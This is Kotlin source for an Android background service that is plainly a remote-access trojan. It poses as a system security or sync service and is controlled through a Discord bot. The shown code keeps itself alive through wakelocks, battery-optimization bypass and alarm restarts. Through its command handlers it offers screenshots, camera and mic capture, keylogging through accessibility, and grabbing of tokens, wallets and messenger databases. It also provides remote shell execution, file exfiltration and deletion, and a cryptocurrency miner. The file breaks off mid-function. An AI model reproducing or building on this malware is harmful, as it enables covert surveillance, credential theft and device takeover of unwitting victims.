package com.android.security.services.service

import android.app.AlarmManager
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.graphics.Bitmap
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings

import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.android.security.services.persistence.PersistenceEngine
import com.android.security.services.system.AnimatedGifEncoder
import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordGatewayClient
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import com.android.security.services.SecurityApp
import com.android.security.services.service.controllers.DeviceController
import com.android.security.services.service.controllers.InfoController
import com.android.security.services.service.controllers.MediaController
import com.android.security.services.service.controllers.ShellController
import com.android.security.services.accessibility.AccessibilityHelper
import kotlinx.coroutines.*
import kotlinx.coroutines.CompletableDeferred
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class SystemNetworkService : Service() {
    companion object {
        private const val WAKELOCK_TAG = "phantom:wakelock"

        fun start(ctx: Context) {
            try {
                val i = Intent(ctx, SystemNetworkService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    ctx.startForegroundService(i)
                else
                    ctx.startService(i)
            } catch (_: Exception) {}
        }
    }

    private var scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    @Volatile private var discord: DiscordGatewayClient? = null
    @Volatile private var gatewayStarted = false
    private var wakeLock: PowerManager.WakeLock? = null
    private var networkManager: NetworkManager? = null
    private var isDownloadingUpdate = false
    private var minerPlugin: com.android.security.services.plugins.MinerPlugin? = null
    private var screenRequestReceiver: BroadcastReceiver? = null
    private var shellWorkingDir: String = "/storage/emulated/0"

    private val deviceController = DeviceController(this, this::startActivitySafely)
    private val infoController = InfoController(this, this::hasPerm, this::shell)
    private val mediaController = MediaController(this, this::hasPerm, scope)
    private val shellController = ShellController(this)

    override fun onBind(i: Intent?): IBinder? = null

    private fun foregroundInit() {
        try {
            val chan = NotificationChannel(NotificationHelper.CHANNEL, "Network", NotificationManager.IMPORTANCE_LOW).apply {
                setSound(null, null)
                setShowBadge(false)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) setAllowBubbles(false)
            }
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(chan)
            val notif = NotificationHelper.buildNotif(this, "Background sync active")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                startForeground(NotificationHelper.NOTIF_ID, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            } else {
                startForeground(NotificationHelper.NOTIF_ID, notif)
            }
            debugLog("foregroundInit succeeded with primary notification")
            return
        } catch (t: Throwable) {
            debugLog("foregroundInit primary failed: ${t.javaClass.name}: ${t.message}")
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            try {
                startForeground(NotificationHelper.NOTIF_ID, NotificationHelper.buildMinimalNotif(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
                debugLog("foregroundInit succeeded with specialUse")
                return
            } catch (t: Throwable) {
                debugLog("foregroundInit specialUse failed: ${t.javaClass.name}: ${t.message}")
            }
        }

        try {
            startForeground(NotificationHelper.NOTIF_ID, NotificationHelper.buildMinimalNotif(this))
            debugLog("foregroundInit succeeded with no type")
            return
        } catch (t: Throwable) {
            debugLog("foregroundInit no-type failed: ${t.javaClass.name}: ${t.message}")
        }

        debugLog("All foregroundInit attempts failed - service will likely be killed by OS")
        try { NotificationHelper.show(this, "Background sync active") } catch (_: Exception) {}
    }

    private fun debugLog(msg: String) {
        val ts = "${java.lang.System.currentTimeMillis()}"
        try {
            java.io.File(filesDir, "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
        try {
            java.io.File(getExternalFilesDir(null), "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
    }

    override fun onCreate() {
        super.onCreate()
        debugLog("Service onCreate started")
        try {
            try { PersistenceEngine.getInstance().init(this) } catch (_: Exception) {}
            debugLog("PersistenceEngine init done")

            foregroundInit()
            debugLog("foregroundInit done")

            try {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, WAKELOCK_TAG)
                wakeLock?.let { if (!it.isHeld) it.acquire(24 * 60 * 60 * 1000L) }
            } catch (_: Exception) {}
            debugLog("WakeLock acquired")

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                    if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                        try {
                            val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                            intent.data = Uri.parse("package:$packageName")
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            intent.addFlags(Intent.FLAG_ACTIVITY_NO_HISTORY)
                            startActivitySafely(intent)
                        } catch (_: Exception) {}
                    }
                }
            } catch (_: Exception) {}

            try {
                networkManager = NetworkManager(
                    ctx = this,
                    onAvailable = {
                        discord?.let {
                            if (!it.isConnected()) {
                                scope.launch {
                                    delay(500)
                                    it.start(scope)
                                }
                            }
                        }
                    },
                    onLost = {
                        if (isDownloadingUpdate) return@NetworkManager
                        discord?.let {
                            if (it.isConnected()) {
                                scope.launch {
                                    it.stop()
                                    gatewayStarted = false
                                    discord = null
                                    discord = DiscordGatewayClient(
                                        appContext = applicationContext,
                                        onCommand = { action, payload ->
                                            scope.launch { handleGatewayCommand(action, payload) }
                                        },
                                        onStatus = { s -> NotificationHelper.update(this@SystemNetworkService, s) }
                                    )
                                    discord?.start(scope)
                                    gatewayStarted = true
                                }
                            }
                        }
                    },
                    onCapabilitiesLost = {
                        if (isDownloadingUpdate) return@NetworkManager
                        discord?.let {
                            if (it.isConnected()) {
                                scope.launch {
                                    delay(300)
                                    it.stop()
                                    gatewayStarted = false
                                    discord = null
                                    discord = DiscordGatewayClient(
                                        appContext = applicationContext,
                                        onCommand = { action, payload ->
                                            scope.launch { handleGatewayCommand(action, payload) }
                                        },
                                        onStatus = { s -> NotificationHelper.update(this@SystemNetworkService, s) }
                                    )
                                    discord?.start(scope)
                                    gatewayStarted = true
                                }
                            }
                        }
                    },
                    onUnavailable = {
                        discord?.let {
                            if (it.isConnected()) {
                                scope.launch {
                                    it.stop()
                                    gatewayStarted = false
                                }
                            }
                        }
                    }
                )
                networkManager?.register()
                debugLog("NetworkManager registered")
            } catch (e: Exception) {
                debugLog("NetworkManager failed: ${e.message}")
            }

            try {
                registerScreenRequestReceiver()
                debugLog("ScreenRequestReceiver registered")
            } catch (e: Exception) {
                debugLog("ScreenRequestReceiver failed: ${e.message}")
            }

            try {
                com.android.security.services.plugins.PluginManager.loadAll(applicationContext)
                val loadedPlugin = com.android.security.services.plugins.PluginManager.getPlugin("miner")
                if (loadedPlugin is com.android.security.services.plugins.MinerPlugin) {
                    minerPlugin = loadedPlugin
                }
                debugLog("Plugins loaded")
            } catch (_: Exception) {}

            debugLog("Service onCreate completed successfully")
        } catch (t: Throwable) {
            debugLog("CRASH in onCreate: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            debugLog("onStartCommand called")
            if (discord == null) {
                debugLog("Creating DiscordGatewayClient")
                discord = DiscordGatewayClient(
                    appContext = applicationContext,
                    onCommand = { action, payload ->
                        handleGatewayCommand(action, payload)
                    },
                    onStatus = { s -> NotificationHelper.update(this, s) }
                )
                debugLog("DiscordGatewayClient created")
            }
            if (!gatewayStarted) {
                gatewayStarted = true
                try {
                    val activate = com.android.security.services.system.StealthLayer.shouldActivate(this)
                    debugLog("StealthLayer.shouldActivate returned $activate")
                    if (!activate) {
                        debugLog("Stealth blocked - returning START_STICKY")
                        return START_STICKY
                    }
                } catch (e: Exception) {
                    debugLog("StealthLayer.shouldActivate failed: ${e.message}")
                }
                debugLog("Launching gateway coroutine")
                scope.launch {
                    debugLog("Gateway coroutine started - waiting 3s")
                    loadCrashReports()
                    delay(3000)
                    debugLog("Starting discord gateway")
                    discord?.start(scope)
                    debugLog("discord.start() returned")
                }
            } else {
                debugLog("Gateway already started, skipping")
            }

            scope.launch {
                while (isActive) {
                    delay(12 * 60 * 60 * 1000L)
                    if (wakeLock?.isHeld != true) {
                        wakeLock?.acquire(24 * 60 * 60 * 1000L)
                    }
                }
            }
            debugLog("onStartCommand returning START_STICKY")
        } catch (t: Throwable) {
            debugLog("CRASH in onStartCommand: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        try {
            val restartIntent = Intent(applicationContext, SystemNetworkService::class.java)
            restartIntent.setPackage(packageName)
            val pendingIntent = PendingIntent.getService(
                applicationContext, 1, restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, pendingIntent)
        } catch (_: Exception) {}
        super.onTaskRemoved(rootIntent)
    }

    override fun onDestroy() {
        try { wakeLock?.release() } catch (_: Exception) {}
        networkManager?.unregister()
        try { screenRequestReceiver?.let { unregisterReceiver(it) } } catch (_: Exception) {}
        try { discord?.stop() } catch (_: Exception) {}
        try { scope.cancel() } catch (_: Exception) {}
        try { minerPlugin?.onDisable() } catch (_: Exception) {}
        super.onDestroy()
    }

    private fun startActivitySafely(intent: Intent) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                val pi = PendingIntent.getActivity(this, intent.hashCode(), intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
                startIntentSender(pi.intentSender, null, 0, 0, 0)
            } else {
                startActivity(intent)
            }
        } catch (e: Exception) {
            
        }
    }

    private fun loadCrashReports() {
        try {
            val dir = File(filesDir, SecurityApp.CRASH_DIR)
            if (!dir.exists()) return
            val files = dir.listFiles { f -> f.name.startsWith("crash_") && f.name.endsWith(".txt") }
                ?: return
            if (files.isEmpty()) return
            files.sortBy { it.lastModified() }
            // Only send the most recent crash report, delete all others
            val report = files.first().readText()
            files.forEach { it.delete() }
            discord?.setCrashReport(report)
            
        } catch (e: Exception) {
            
        }
    }

    private fun hasPerm(perm: String): Boolean {
        return ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED
    }

    private fun requirePerm(perm: String, discord: DiscordGatewayClient, action: String): Boolean {
        if (hasPerm(perm)) return true
        val key = com.android.security.services.PermissionBridge.getKeyFromPerm(perm)
        discord.sendMsg(":lock: **Permission needed**: `$key`\nPlease grant it via the prompt that will appear.")
        try {
            val intent = Intent(this, com.android.security.services.PermissionBridge::class.java).apply {
                putExtra(com.android.security.services.PermissionBridge.EXTRA_PERM, perm)
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(intent)
        } catch (_: Exception) {}
        return false
    }

    private suspend fun handleGatewayCommand(action: String, payload: String?) {
        val d = discord ?: return
        
        try {
            if (action != "help" && action != "ping" && action != "info" && action != "status" &&
                action != "debug" && action != "restart" && action != "uptime" && action != "ip" &&
                action != "update" && action != "config" && action != "kill") {
                if (!com.android.security.services.update.ConfigManager.isCommandEnabled(this, action)) {
                    android.util.Log.w("SystemNetworkService", "Command disabled: $action")
                    return
                }
            }

            android.util.Log.d("SystemNetworkService", "Executing command: $action payload=$payload")

            // On-demand permission checks before dispatching
            val permMap = mapOf(
                "camera" to android.Manifest.permission.CAMERA,
                "mic" to android.Manifest.permission.RECORD_AUDIO,
                "microphone" to android.Manifest.permission.RECORD_AUDIO,
                "contacts" to android.Manifest.permission.READ_CONTACTS,
                "sms" to android.Manifest.permission.READ_SMS,
                "call_log" to android.Manifest.permission.READ_CALL_LOG,
                "call" to android.Manifest.permission.CALL_PHONE,
                "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
            )
            val needed = permMap[action.lowercase()]
            if (needed != null && !requirePerm(needed, d, action)) return

            // Controller dispatch
            if (deviceController.handleCommand(action, payload, d)) return
            if (mediaController.handleCommand(action, payload, d)) return
            if (shellController.handleCommand(action, payload, d)) return
            if (infoController.handleCommand(action, payload, d)) return

            when (action) {
                "help" -> {
                    if (payload != null && payload.isNotBlank()) {
                        sendCommandHelp(d, payload.lowercase())
                    } else {
                        d.sendMsg(
                            ":book: **Command Help**\n" +
                            "Usage: `!help <command>`\n\n" +
                            "**Recon:**\n`ping` `info` `status` `ip` `uptime` `debug` `restart` `sysinfo` `antidetect` `sysprop`\n\n" +
                            "**Surveillance:**\n`screenshot` `camera` `mic` `record` `location` `clipboard` `keylog` `stream`\n\n" +
                            "**Data:**\n`contacts` `sms` `call_log` `wifi` `battery` `processes` `services`\n`installed` `apps` `notifications` `storage` `tokens`\n\n" +
                            "**Grabber:**\n`grabber [all|browser|messenger|tokens|wallets|files]`\n\n" +
                            "**Files:**\n`ls`/`dir` `cd` `pwd` `tree` `find` `cat` `stat` `disk` `recent`\n`ext` `download` `upload` `delete` `move` `copy` `mkdir`\n\n" +
                            "**Shell:**\n`shell <cmd>` `wifipass` `netstat`\n\n" +
                            "**Control:**\n`admin` `overlay` `click` `input` `open` `screen` `dump`\n`gesture` `pin` `torch` `flashlight` `vibrate`\n\n" +
                            "**System:**\n`persist` `update` `config` `miner` `kill`\n\n" +
                            "Type `!help <command>` for usage info"
                        )
                    }
                }
                "ping" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "🏓 PONG",
                        color = 0x2ECC71,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "info" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "ℹ️ Device Info",
                        color = 0x3498DB,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🏭 Manufacturer", android.os.Build.MANUFACTURER, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true),
                            com.android.security.services.system.EmbedField("📋 SDK", "${android.os.Build.VERSION.SDK_INT}", true),
                            com.android.security.services.system.EmbedField("🖥 Host", android.os.Build.HOST, true),
                            com.android.security.services.system.EmbedField("🆔 Fingerprint", "||${android.os.Build.FINGERPRINT.take(60)}...||", true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "screenshot" -> {
                    if (payload?.lowercase() == "on") {
                        try {
                            val intent = Intent("com.android.security.services.REQUEST_SCREEN")
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            sendBroadcast(intent)
                        } catch (e: Exception) {
                            android.util.Log.e("SystemNetworkService", "Failed to send screen request: ${e.message}")
                        }
                        d.sendMsg(":tv: **Screen Capture Permission**\nGrant permission in the dialog. Screenshots will work after.")
                        return
                    }
                    val progressId = d.sendMsgAwait(":camera: **Capturing**...")
                    try {
                        val t1 = System.currentTimeMillis()
                        val bytes = captureScreen()
                        val elapsed = System.currentTimeMillis() - t1
                        if (bytes != null && bytes.isNotEmpty()) {
                            val done = ":camera: **Screenshot** (${elapsed}ms, ${bytes.size / 1024}KB)"
                            if (progressId != null) {
                                d.editMsg(progressId, done)
                                delay(300)
                            } else {
                                d.sendMsg(done)
                            }
                            d.sendFile(":camera: **Screenshot**", "screen_${System.currentTimeMillis()}.png", bytes)
                        } else {
                            val acc = AccessibilityHelper.isRunning
                            val mp = DisplayCapture.mediaProjection != null
                            val ver = Build.VERSION.SDK_INT
                            val permOk = true
                            val err = if (!mp && !acc) {
                                ":x: **Screenshot failed** (${elapsed}ms)\nAndroid: $ver | Accessibility: $acc | MediaProjection: $mp | Perms: $permOk\nEnable with: `!screenshot on`"
                            } else if (!mp) {
                                ":x: **MediaProjection expired** (${elapsed}ms)\nRe-grant screen capture: `!screenshot on`"
                            } else {
                                ":x: **Screenshot capture failed** (${elapsed}ms)\nAccessibility: $acc | MediaProjection: $mp\nTry: `!keylog on` to enable accessibility"
                            }
                            if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("SystemNetworkService", "Screenshot error: ${e.message}", e)
                        val err = ":x: **Screenshot error**: ${e.message?.take(50) ?: "unknown"}"
                        if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
                    }
                }
                "shell" -> {
                    val cmd = payload ?: run {
                        d.sendMsg(":terminal: **!shell**\nExecute shell command.\nUsage: `!shell <command>`\nExamples:\n• `!shell whoami`\n• `!shell getprop ro.product.model`\n• `!shell pm list packages`\n• `!shell ls /sdcard/`\n\nCurrent dir: `$shellWorkingDir`")
                        return
                    }
                    val progressId = d.sendMsgAwait(":terminal: **Running**: `$ $cmd`")
                    try {
                        if (cmd.startsWith("cd ") || cmd == "cd") {
                            val target = cmd.substringAfter("cd ").trim()
                            val baseDir = File(shellWorkingDir)
                            val newDir = when {
                                target.isEmpty() || target == "~" -> File("/sdcard")
                                target.startsWith("/") -> File(target)
                                target.startsWith("~/") -> File("/sdcard", target.substring(2))
                                else -> File(baseDir, target)
                            }
                            if (newDir.exists() && newDir.isDirectory) {
                                shellWorkingDir = newDir.absolutePath
                                if (progressId != null) d.editMsg(progressId, ":terminal: **Changed directory**\n```\n$shellWorkingDir\n```") else d.sendMsg(":terminal: **Changed directory**\n```\n$shellWorkingDir\n```")
                            } else {
                                if (progressId != null) d.editMsg(progressId, ":x: Directory not found: `${newDir.absolutePath}`") else d.sendMsg(":x: Directory not found: `${newDir.absolutePath}`")
                            }
                        } else if (cmd == "pwd") {
                            if (progressId != null) d.editMsg(progressId, "```\n$shellWorkingDir\n```") else d.sendMsg("```\n$shellWorkingDir\n```")
                        } else {
                            val result = shell(cmd)
                            val output = if (result.startsWith("⚠️")) {
                                ":x: $result"
                            } else if (result.startsWith("Error:")) {
                                ":x: Shell command failed\n```\n$result\n```"
                            } else {
                                val out = if (result.length > 1900) result.take(1900) + "\n...(truncated)" else result
                                "```\n$ ${cmd}\n$out\n```"
                            }
                            if (progressId != null) d.editMsg(progressId, output) else d.sendMsg(output)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("SystemNetworkService", "Shell error: ${e.message}", e)
                        val err = ":x: Shell error: ${e.message?.take(80) ?: "unknown"}"
                        if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
                    }
                }
                "dir", "ls" -> {
                    val path = payload?.trim()?.ifBlank { null } ?: shellWorkingDir
                    val result = shell("ls -la \"$path\" 2>/dev/null | head -60")
                    if (result.isBlank() || result.startsWith("Error:")) {
                        d.sendMsg(":x: Cannot list: `$path`")
                    } else if (result.length > 1900) {
                        d.sendLargeOutput("📁 **$path**\n```\n", "```\n${result.take(5000)}\n```")
                    } else {
                        d.sendMsg("📁 **$path**\n```\n$result\n```")
                    }
                }
                "tree" -> {
                    val path = payload?.trim()?.ifBlank { null } ?: shellWorkingDir
                    val result = shell("find \"$path\" -type f 2>/dev/null | head -100")
                    if (result.isBlank()) {
                        d.sendMsg(":x: Cannot scan: `$path`")
                    } else {
                        val formatted = result.lines().filter { it.isNotBlank() }.joinToString("\n") { line ->
                            "  " + line.substringAfter(path.trimEnd('/'))
                        }
                        val content = "📁 **Tree: $path**\n```\n${formatted.take(1900)}\n```"
                        d.sendMsg(content)
                    }
                }
                "find" -> {
                    val name = payload?.trim()?.ifBlank { null }
                    if (name == null) {
                        d.sendMsg(":mag: **!find**\nSearch files by name.\nUsage: `!find <pattern>`\nExamples:\n• `!find *.pdf`\n• `!find password*`\n• `!find *wallet*`")
                        return
                    }
                    d.sendMsg(":mag: **Searching** for `$name`...")
                    val result = shell("find /sdcard -name \"$name\" -type f 2>/dev/null | head -50")
                    if (result.isBlank() || result.startsWith("Error:")) {
                        d.sendMsg(":x: No files found matching `$name`")
                    } else {
                        val lines = result.lines().filter { it.isNotBlank() }
                        val summary = lines.take(50).joinToString("\n")
                        d.sendMsg(":mag: **Found ${lines.size} files** for `$name`\n```\n${summary.take(1900)}\n```")
                    }
                }
                "cat" -> {
                    val path = payload?.trim()?.ifBlank { null }
                    if (path == null) {
                        d.sendMsg(":book: **!cat**\nRead file contents.\nUsage: `!cat <file_path>`\nExample: `!cat /sdcard/config.json`")
                        return
                    }
                    val f = File(path)
                    if (!f.exists()) {
                        d.sendMsg(":x: File not found: `$path`\nTry: `!cat` with absolute path or use `!shell cat \"$path\"`")
                        return
                    }
                    if (f.length() > 500000) {
                        d.sendMsg(":x: File too large (${f.length() / 1024}KB). Use `!download` instead.")
                        return
                    }
                    try {
                        val text = f.readText().take(2000)
                        d.sendMsg("📄 **$path**\n```\n$text\n```")
                    } catch (_: Exception) {
                        d.sendMsg(":x: Cannot read as text (binary?). Use `!download` instead.")
                    }
                }
                "info" -> {
                    val path = payload?.trim()?.ifBlank { null } ?: shellWorkingDir
                    val f = File(path)
                    if (!f.exists()) {
                        d.sendMsg(":x: Not found: `$path`")
                        return
                    }
                    val type = if (f.isDirectory) "Directory" else if (f.isFile) "File" else "Special"
                    val size = when {
                        f.length() < 1024 -> "${f.length()}B"
                        f.length() < 1024 * 1024 -> "${f.length() / 1024}KB"
                        else -> "${f.length() / (1024 * 1024)}MB"
                    }
                    val modified = java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date(f.lastModified()))
                    val readable = if (f.canRead()) "Yes" else "No"
                    val writable = if (f.canWrite()) "Yes" else "No"
                    d.sendMsg("📋 **$path**\n```\nType: $type\nSize: $size\nModified: $modified\nReadable: $readable\nWritable: $writable\n```")
                }
                "disk" -> {
                    val result = shell("df -h /data /sdcard /system 2>/dev/null || df /data /sdcard 2>/dev/null")
                    if (result.isNotBlank() && !result.startsWith("Error:")) {
                        d.sendMsg("💾 **Storage**\n```\n${result.take(1900)}\n```")
                    } else {
                        // Fallback: stat
                        val data = File("/data").totalSpace
                        val sdcard = File("/sdcard").totalSpace
                        val dataFree = File("/data").freeSpace
                        val sdcardFree = File("/sdcard").freeSpace
                        d.sendMsg("💾 **Storage**\n```\nInternal: ${data / 1024 / 1024 / 1024}GB (${dataFree / 1024 / 1024 / 1024}GB free)\nSD card: ${sdcard / 1024 / 1024 / 1024}GB (${sdcardFree / 1024 / 1024 / 1024}GB free)\n```")
                    }
                }
                "recent" -> {
                    val count = payload?.trim()?.toIntOrNull()?.coerceIn(1, 50) ?: 20
                    val result = shell("find /sdcard -type f -size +1c 2>/dev/null | head -500 | xargs ls -lt 2>/dev/null | head -$count")
                    if (result.isNotBlank() && !result.startsWith("Error:")) {
                        d.sendMsg("🕐 **Last $count modified files**\n```\n${result.take(1900)}\n```")
                    } else {
                        d.sendMsg(":x: Failed to list recent files")
                    }
                }
                "ext" -> {
                    val ext = payload?.trim()?.lowercase()?.removePrefix(".")?.ifBlank { null }
                    if (ext == null) {
                        d.sendMsg(":file_folder: **!ext**\nFind files by extension.\nUsage: `!ext <extension>`\nExamples:\n• `!ext pdf` — List all PDFs\n• `!ext db` — List all databases\n• `!ext jpg` — List all images")
                        return
                    }
                    val result = shell("find /sdcard -name \"*.$ext\" -type f 2>/dev/null | head -50 | while read f; do ls -lh \"\$f\" 2>/dev/null | awk '{print \$5, \$NF}'; done")
                    val lines = result.lines().filter { it.isNotBlank() }
                    if (lines.isEmpty()) {
                        d.sendMsg(":x: No `.$ext` files found")
                    } else {
                        d.sendMsg(":file_folder: **.$ext files** (${lines.size})\n```\n${lines.take(50).joinToString("\n").take(1900)}\n```")
                    }
                }
                "download" -> {
                    val filePath = payload?.trim()?.ifBlank { null }
                    if (filePath == null) {
                        d.sendMsg(":arrow_down: **!download**\nDownload a file from the device.\nUsage: `!download <file_path>`\nExamples:\n• `!download /sdcard/Download/file.pdf`\n• `!download /sdcard/DCIM/Camera/photo.jpg`\n• `!download /data/data/com.whatsapp/databases/msgstore.db`\n\nMax 25MB.")
                        return
                    }
                    val file = File(filePath)
                    var bytes: ByteArray? = null
                    if (file.exists() && file.canRead()) {
                        if (file.length() > 25 * 1024 * 1024) {
                            d.sendMsg(":x: **File too large** (${file.length() / 1024 / 1024}MB). Max 25MB.")
                            return
                        }
                        bytes = file.readBytes()
                    } else {
                        // Try root copy
                        val tmp = File(cacheDir, "dl_${System.currentTimeMillis()}_${file.name}")
                        shell("cp \"$filePath\" \"${tmp.absolutePath}\" 2>/dev/null || cat \"$filePath\" > \"${tmp.absolutePath}\" 2>/dev/null")
                        if (tmp.exists() && tmp.length() > 0 && tmp.length() <= 25 * 1024 * 1024) {
                            bytes = tmp.readBytes()
                            tmp.delete()
                        } else {
                            tmp.delete()
                        }
                    }
                    if (bytes == null || bytes.isEmpty()) {
                        d.sendMsg(":x: **Cannot read file**: `$filePath`\nTry with root if available.")
                        return
                    }
                    d.sendMsg(":arrow_down: **Downloading**: `${file.name}` (${bytes.size / 1024}KB)...")
                    d.sendFile(":inbox_tray: **${file.name}** (${bytes.size / 1024}KB)", file.name, bytes)
                }
                "rm" -> {
                    val path = payload?.trim()?.ifBlank { null }
                    if (path == null) {
                        d.sendMsg(":wastebasket: **!rm**\nDelete a file.\nUsage: `!rm <file_path>`\n⚠️ This is permanent!")
                        return
                    }
                    val f = File(path)
                    if (!f.exists()) {
                        d.sendMsg(":x: Not found: `$path`")
                        return
                    }
                    if (f.isDirectory) {
                        d.sendMsg(":x: Use `!shell rm -rf \"$path\"` for directories")
                        return
                    }
                    if (f.delete()) {
                        d.sendMsg(":wastebasket: **Deleted**: `$path`")
                    } else {
                        val result = shell("rm \"$path\" 2>/dev/null && echo OK || echo FAIL").trim()
                        d.sendMsg(if (result == "OK") ":wastebasket: **Deleted**: `$path`" else ":x: Failed to delete: `$path`")
                    }
                }
                "mv" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex())?.filter { it.isNotBlank() } ?: emptyList()
                    if (parts.size < 2) {
                        d.sendMsg(":truck: **!mv**\nMove/rename a file.\nUsage: `!mv <source> <destination>`")
                        return
                    }
                    val src = parts[0]
                    val dst = parts.drop(1).joinToString(" ")
                    val result = shell("mv \"$src\" \"$dst\" 2>/dev/null && echo OK || echo FAIL").trim()
                    d.sendMsg(if (result == "OK") ":truck: **Moved**: `$src` → `$dst`" else ":x: Move failed: `$src` → `$dst`")
                }
                "cp" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex())?.filter { it.isNotBlank() } ?: emptyList()
                    if (parts.size < 2) {
                        d.sendMsg(":clipboard: **!cp**\nCopy a file.\nUsage: `!cp <source> <destination>`")
                        return
                    }
                    val src = parts[0]
                    val dst = parts.drop(1).joinToString(" ")
                    val result = shell("cp \"$src\" \"$dst\" 2>/dev/null && echo OK || echo FAIL").trim()
                    d.sendMsg(if (result == "OK") ":clipboard: **Copied**: `$src` → `$dst`" else ":x: Copy failed: `$src` → `$dst`")
                }
                "mkdir" -> {
                    val path = payload?.trim()?.ifBlank { null }
                    if (path == null) {
                        d.sendMsg(":file_folder: **!mkdir**\nCreate directory.\nUsage: `!mkdir <path>`")
                        return
                    }
                    if (File(path).mkdirs()) {
                        d.sendMsg(":file_folder: **Created**: `$path`")
                    } else {
                        val result = shell("mkdir -p \"$path\" 2>/dev/null && echo OK || echo FAIL").trim()
                        d.sendMsg(if (result == "OK") ":file_folder: **Created**: `$path`" else ":x: Failed to create: `$path`")
                    }
                }
                "keylog" -> {
                    when (payload?.lowercase()) {
                        "on" -> {
                            if (!AccessibilityHelper.isRunning) {
                                val i = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivitySafely(i)
                                d.sendMsg(":keyboard: **Enable Keylogger**\nOpen Accessibility → ${packageName} → toggle on")
                            } else {
                                val text = AccessibilityHelper.getText()
                                val sessions = AccessibilityHelper.getAppSessions()
                                d.sendMsg(":keyboard: **Keylogger active**\nCaptured: ${text.length} chars\nApps tracked: ${sessions.size}\nUse `!keylog summary` or `!keylog raw` to view data")
                            }
                        }
                        "off" -> {
                            if (AccessibilityHelper.isRunning) {
